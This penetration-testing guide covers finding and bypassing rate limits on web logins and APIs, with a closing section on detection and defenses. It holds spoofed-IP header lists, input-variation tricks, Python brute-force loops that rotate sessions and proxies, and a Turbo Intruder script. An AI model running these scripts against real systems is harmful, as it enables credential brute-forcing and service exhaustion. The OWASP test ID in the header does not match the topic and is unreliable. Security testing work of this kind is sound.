# Rate Limiting Abuse and Bypass

> **OWASP Mapping:** WSTG-BUSL-09 — Test Upload of Malicious Files
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-799 — Improper Control of Interaction Frequency
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

Rate limiting is a fundamental security control that restricts how frequently a user can perform a given action. It defends against brute-force attacks, credential stuffing, API abuse, denial of service, scraping, and enumeration. When rate limiting is absent, misconfigured, or bypassable, attackers gain the ability to perform high-volume attacks that would otherwise be infeasible.

Rate limit bypass testing is a core component of web application penetration testing because nearly every critical function depends on rate limiting as a defense layer. Login pages, password resets, OTP verification, API endpoints, search functionality, and registration forms all assume that an attacker cannot make unlimited requests. Breaking that assumption often escalates a theoretical vulnerability into a practical exploit -- for example, turning a 6-digit OTP from computationally infeasible (1 million combinations) to trivially brute-forceable.

The detection risk for rate limit bypass is medium because aggressive testing generates high request volumes that may trigger WAF alerts or anomaly detection. However, sophisticated bypass techniques that distribute requests across identifiers may evade detection.

---

## Technical Deep-Dive

### Rate Limit Detection Methodology

Before attempting bypass, determine what rate limiting exists:

**Step 1: Identify the rate-limited action**
Send 50-100 rapid requests to the target endpoint and observe:
- At what count does the response change?
- What does the rate-limited response look like (HTTP 429, CAPTCHA, block page)?
- Is the limit per IP, per session, per account, or per some other identifier?
- Does the limit reset on a fixed window (e.g., every 60 seconds) or sliding window?
- Is there a Retry-After header indicating the cooldown period?

**Step 2: Determine the limiting mechanism**
```http
# Check response headers for rate limit information
X-RateLimit-Limit: 100
X-RateLimit-Remaining: 0
X-RateLimit-Reset: 1679529600
Retry-After: 60
```

**Step 3: Identify the key used for limiting**
Test whether the limit is tied to:
- Source IP address
- Session cookie
- API key
- Username/account
- A combination of the above

Change each identifier independently and observe whether the rate limit resets.

### Rate Limit Bypass Techniques

#### IP-Based Bypass via Header Manipulation

Many applications behind reverse proxies or load balancers determine the client IP from HTTP headers rather than the TCP connection. Manipulating these headers can reset IP-based rate limits:

```http
# Standard IP spoofing headers
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
X-Forwarded: 127.0.0.1
Forwarded-For: 127.0.0.1
Forwarded: for=127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
X-Original-URL: 127.0.0.1
Client-IP: 127.0.0.1
```

**Rotating IP values with each request:**
```http
# Request 1
X-Forwarded-For: 10.0.0.1

# Request 2
X-Forwarded-For: 10.0.0.2

# Request 3
X-Forwarded-For: 10.0.0.3
```

Use Burp Intruder with a pitchfork attack type: one payload position for the attack parameter, another for the rotating IP header.

**IPv6 exploitation:**
Some rate limiters only track IPv4. If the application accepts IPv6 connections, the rate limit may not apply:
```http
X-Forwarded-For: ::1
X-Forwarded-For: ::ffff:127.0.0.1
```

#### Case Variation in Parameters

If the rate limit is keyed on the exact parameter value, case variations may bypass it:

```http
# Rate limit tracks "admin@target.com"
POST /login
username=admin@target.com&password=attempt1

# These may be treated as different users by the rate limiter but same user by the application
POST /login
username=Admin@target.com&password=attempt2

POST /login
username=ADMIN@TARGET.COM&password=attempt3

POST /login
username=admin@Target.Com&password=attempt4
```

This works when the rate limiter uses case-sensitive matching but the application normalizes to lowercase before authentication.

#### Null Bytes and Whitespace

Adding invisible characters that the application strips but the rate limiter counts:

```http
# Original
username=admin@target.com

# With null byte
username=admin@target.com%00

# With trailing whitespace
username=admin@target.com%20

# With tab
username=admin@target.com%09

# With zero-width space (Unicode)
username=admin@target.com%E2%80%8B

# With soft hyphen
username=admin%C2%ADname@target.com
```

#### Different Endpoints for the Same Function

Applications often expose the same functionality through multiple endpoints:

```http
# Web login
POST /login
POST /signin
POST /auth/login
POST /api/v1/auth
POST /api/v2/auth

# Mobile API
POST /mobile/login
POST /api/mobile/auth

# Legacy endpoints
POST /old/login
POST /legacy/authenticate

# SSO/OAuth
POST /oauth/token
POST /saml/login
```

Rate limiting applied to `/login` may not cover `/api/v1/auth`. Test each endpoint independently.

#### HTTP Method Switching

```http
# Rate-limited POST
POST /api/login HTTP/1.1
Content-Type: application/json
{"username": "admin", "password": "test"}

# Try GET with query parameters
GET /api/login?username=admin&password=test HTTP/1.1

# Try PUT
PUT /api/login HTTP/1.1
Content-Type: application/json
{"username": "admin", "password": "test"}

# Try with different Content-Type
POST /api/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded
username=admin&password=test
```

Some frameworks route all HTTP methods to the same handler but rate limiters may only monitor POST.

#### Session Rotation

If the rate limit is tied to the session cookie:

```python
import requests

for password in password_list:
    # Create a new session for each attempt
    session = requests.Session()

    # Get a fresh session cookie
    session.get("https://target.com/login")

    # Attempt login with fresh session
    response = session.post("https://target.com/login", data={
        "username": "admin",
        "password": password
    })

    if "Invalid" not in response.text:
        print(f"Found: {password}")
        break
```

#### Unicode Character Substitution

Use Unicode characters that normalize to the same value:

```
Original: admin
Unicode variants:
  - \u0061dmin  (Unicode 'a')
  - \u2061dmin  (Function application character)
  - \uff41dmin  (Fullwidth 'a')
  - adm\u0131n  (Dotless i - Turkish locale)
```

The rate limiter sees different strings; the application may normalize them to the same value.

#### Parameter Pollution

```http
# Original
POST /login
username=admin&password=test

# Parameter pollution - which value does the app use? Which does the rate limiter count?
POST /login
username=decoy&username=admin&password=test

# In URL + body
POST /login?username=decoy
username=admin&password=test
```

### Resource Exhaustion Within Rate Limits

Even when rate limits are enforced, attackers can exhaust resources by maximizing the cost of each allowed request:

**Expensive queries:**
```http
# Search with wildcard matching
GET /api/search?q=*&include=all&format=full&limit=10000

# Deep pagination
GET /api/users?page=999999&per_page=100

# Complex filters
GET /api/data?filter=column1>0%20AND%20column2<999999%20AND%20...
```

**Large payload processing:**
```http
POST /api/upload HTTP/1.1
Content-Type: application/json

{"data": "A" * 10000000}  # 10MB JSON payload within upload limit
```

**Zip bombs and compression attacks:**
Submit highly compressed data that expands to enormous size when decompressed server-side.

### API vs. Web Rate Limiting

APIs and web interfaces often have separate rate limiting configurations:

| Aspect | Web | API |
|---|---|---|
| Rate limit mechanism | Session/cookie-based | API key or token-based |
| Typical limits | 10-50 requests/minute | 100-1000 requests/minute |
| Bypass approach | Session rotation | Key rotation, header manipulation |
| Monitoring | WAF/CDN | API gateway |
| Response format | HTML with CAPTCHA | JSON with 429 status |

Test both interfaces: the web login might have strict rate limiting while the API login endpoint does not.

### Distributed Rate Limit Bypass

When single-source bypasses fail, distribute the attack:

**Using multiple source IPs:**
```python
import requests

proxies = [
    "http://proxy1:8080",
    "http://proxy2:8080",
    "http://proxy3:8080",
    # ... pool of rotating proxies
]

for i, password in enumerate(password_list):
    proxy = {"http": proxies[i % len(proxies)], "https": proxies[i % len(proxies)]}
    response = requests.post(
        "https://target.com/login",
        data={"username": "admin", "password": password},
        proxies=proxy
    )
```

**Cloud function distribution:**
Deploy lambda functions across multiple regions, each making a small number of requests that individually stay under the rate limit.

### Burp Suite Techniques

**Intruder with Throttling:**
1. Send the target request to Intruder
2. Configure the payload (passwords, OTP values, etc.)
3. Under Intruder > Resource Pool, set throttle to stay just under the rate limit
4. Example: if the limit is 10 requests/minute, set a 6500ms delay between requests
5. This is slower but avoids triggering rate limit responses

**Turbo Intruder for High-Speed Testing:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=50,
                          requestsPerConnection=100,
                          pipeline=True)
    for word in open('/path/to/wordlist.txt'):
        engine.queue(target.req, word.rstrip(),
                     headers={"X-Forwarded-For": "10.0.0.%d" % random.randint(1, 254)})

def handleResponse(req, interesting):
    if req.status != 429:
        table.add(req)
```

**Match-and-Replace for Header Rotation:**
Configure Burp's session handling rules to add a rotating X-Forwarded-For header:
1. Project options > Sessions > Session Handling Rules
2. Add a rule that applies to all requests to the target
3. Use a macro that generates a random IP and adds it as X-Forwarded-For
4. Alternatively, use the "Add/modify header" action with Burp extensions like "IP Rotate"

**Testing rate limit scope:**
Use Repeater to send the same request multiple times while changing one variable at a time (IP header, session cookie, username case) to determine exactly what the rate limit is keyed on.

---

## Detection & Mitigation Awareness

**Detection indicators:**
- High volume of requests from a single session or IP in a short window
- Requests with unusual or inconsistent X-Forwarded-For headers
- Multiple failed authentication attempts with pattern variations (case changes, added characters)
- Requests arriving at exactly the rate limit threshold (automated throttling)

**Common defenses:**
- Rate limiting keyed on normalized input (lowercase email, stripped whitespace)
- Multiple rate limit layers: per-IP, per-session, per-account, and global
- Exponential backoff: increasing cooldown after successive failures
- CAPTCHA insertion after threshold
- Account lockout after N failed attempts (with lockout duration)
- Anomaly-based detection that looks for distributed patterns

---

## Cross-References

- [Brute Force and Credential Stuffing](../04-authentication-attacks/brute-force-and-credential-stuffing.md) -- attacks that rate limiting is designed to prevent
- [Race Conditions](../08-server-side-attacks/race-conditions.md) -- timing-based bypass of rate-limited operations
- [Payment Manipulation](payment-manipulation.md) -- rate limiting on financial endpoints
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) -- API-specific rate limiting patterns

---

## References

- OWASP WSTG: WSTG-BUSL-09
- CWE-799: Improper Control of Interaction Frequency
- PortSwigger Research: "Bypassing Rate Limits"
- OWASP Testing Guide v4.2: Testing for Rate Limiting
- "Bug Bounty Bootcamp" by Vickie Li -- Rate Limit Bypass chapter
